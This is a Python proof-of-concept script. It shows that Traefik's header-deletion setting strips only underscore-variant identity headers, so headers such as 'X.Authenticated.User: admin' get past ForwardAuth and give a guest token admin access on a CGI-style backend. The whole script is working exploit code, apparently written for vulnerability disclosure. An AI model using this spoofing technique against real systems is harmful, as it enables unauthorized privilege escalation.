#!/usr/bin/env python3
"""Proof: Traefik underscoreHeadersStrategy=delete only strips '_' header names; other
separator variants ('.', '~') of the ForwardAuth identity header pass through and a
CGI-style backend maps them to the same HTTP_X_AUTHENTICATED_USER variable.
usage: python3 -I proof.py http://127.0.0.1:8080"""
import http.client, json, sys, urllib.parse

base = urllib.parse.urlsplit(sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8080")
GUEST = "Bearer guest-token-0001"  # built-in account of the sign-in service

def get(path, extra):
    c = http.client.HTTPConnection(base.hostname, base.port or 80, timeout=10)
    c.putrequest("GET", path)
    for k, v in extra:
        c.putheader(k, v)
    c.endheaders()
    r = c.getresponse(); body = r.read().decode("latin1"); c.close()
    try: body = json.loads(body)
    except Exception: pass
    return r.status, body

def main():
    ok = True
    # Control 0: without a token the sign-in service refuses.
    s, b = get("/admin", [])
    print("control no-token        ->", s, b); ok &= s == 401
    # Control 1: guest is denied /admin.
    s, b = get("/admin", [("Authorization", GUEST)])
    print("control guest           ->", s, b); ok &= s == 403
    # Control 2: dashed spoof is overwritten by ForwardAuth authResponseHeaders.
    s, b = get("/admin", [("Authorization", GUEST), ("X-Authenticated-User", "admin")])
    print("control dash spoof      ->", s, b); ok &= s == 403
    # Control 3: underscore spoof is removed by underscoreHeadersStrategy=delete (the fix).
    s, b = get("/admin", [("Authorization", GUEST), ("X_Authenticated_User", "admin")])
    print("control underscore spoof->", s, b); ok &= s == 403
    if not ok:
        print("controls did not hold; cannot demonstrate gap"); print("PROOF: FAIL"); sys.exit(1)
    # Gap: same header name with '.' separators survives the fix and wins at the backend.
    gap = False
    for name in ("X.Authenticated.User", "X~Authenticated~User"):
        s, b = get("/admin", [("Authorization", GUEST), (name, "admin")])
        print(f"gap {name:22s}->", s, b)
        if s == 200 and isinstance(b, dict) and b.get("area") == "admin" and b.get("user") == "admin":
            gap = True
    if gap:
        print("PROOF: OK"); sys.exit(0)
    print("PROOF: FAIL"); sys.exit(1)

main()
